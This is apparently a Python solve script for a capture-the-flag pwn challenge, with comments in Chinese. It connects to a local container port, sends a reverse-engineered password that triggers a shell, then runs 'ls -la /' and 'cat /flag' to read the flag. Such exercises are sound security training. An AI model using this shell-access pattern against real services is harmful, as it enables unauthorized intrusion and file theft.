import socket
import time

# 1. 配置目标
# 请注意：这里必须填题目开启容器后显示的那个端口号！
HOST = '127.0.0.1' 
PORT = 38347   # <--- 请务必修改为你当前容器的端口号
TIMEOUT = 5    # 设置超时时间

# 2. 构造 Payload (硬编码密码 + Shell 命令)
# 解释：
# 1. 'f8fqgfm' -> 逆向分析得到的密码，通过 strcmp 校验后触发 system("/bin/sh")
# 2. 'cat flag' -> 获取 shell 后执行的命令，读取 flag
# 3. b'\n'     -> 模拟回车键，确保命令发送
PAYLOAD_PASSWORD = b'f8fqgfm'
# COMMANDS_TO_RUN = [b'ls', b'cat flag'] 
# 同时也找一下有没有 flag.txt 或者隐藏文件
COMMANDS_TO_RUN = [b'ls -la /', b'cat /flag']

print(f"[*] 目标服务: {HOST}:{PORT}")
print("[*] 正在尝试建立 TCP 连接...")

try:
    # 建立 Socket 连接 (Pwn 题使用的是原始 TCP 通信，而不是 HTTP)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(TIMEOUT)
    s.connect((HOST, PORT))
    
    print(f"[+] 连接成功！")
    print("=" * 50)

    # 1. 接收欢迎语 (清理缓冲区)
    # 程序会输出 "咦↑↑↑~~~" 等内容
    banner = s.recv(1024) 
    print(f"[-] 收到欢迎语:\n{banner.decode(errors='ignore').strip()}")

    # 2. 发送密码
    print(f"\n[?] 正在发送密码: {PAYLOAD_PASSWORD.decode()}")
    s.sendall(PAYLOAD_PASSWORD + b'\n') # 发送密码 + 回车
    time.sleep(0.5) # 等待服务器反应

    # 3. 接收验证结果
    # 如果密码正确，服务器会输出乱码提示，然后静默给 Shell
    auth_res = s.recv(1024)
    print(f"[-] 收到响应: {auth_res.decode(errors='ignore').strip()}")

    # 4. 循环执行命令
    print("\n[*] 密码似乎正确，正在尝试执行 Shell 命令...")
    
    for cmd in COMMANDS_TO_RUN:
        print(f"[>] 发送命令: {cmd.decode()}")
        s.sendall(cmd + b'\n')
        
        # 接收命令回显
        time.sleep(0.5) # 给一点时间让命令执行
        response = s.recv(4096) # 接收结果
        
        result_text = response.decode(errors='ignore').strip()
        print(f"[<] 命令回显结果如下：")
        print("-" * 30)
        print(result_text)
        print("-" * 30)

        # 简单的自动判定
        if "{" in result_text and "}" in result_text:
             print("\n[🎉] 恭喜！拿到 Flag 了！吼吼吼😆！")
             break

except Exception as e:
    print(f"[-] 发生错误: {e}")
finally:
    print("\n[*] 关闭连接")
    s.close()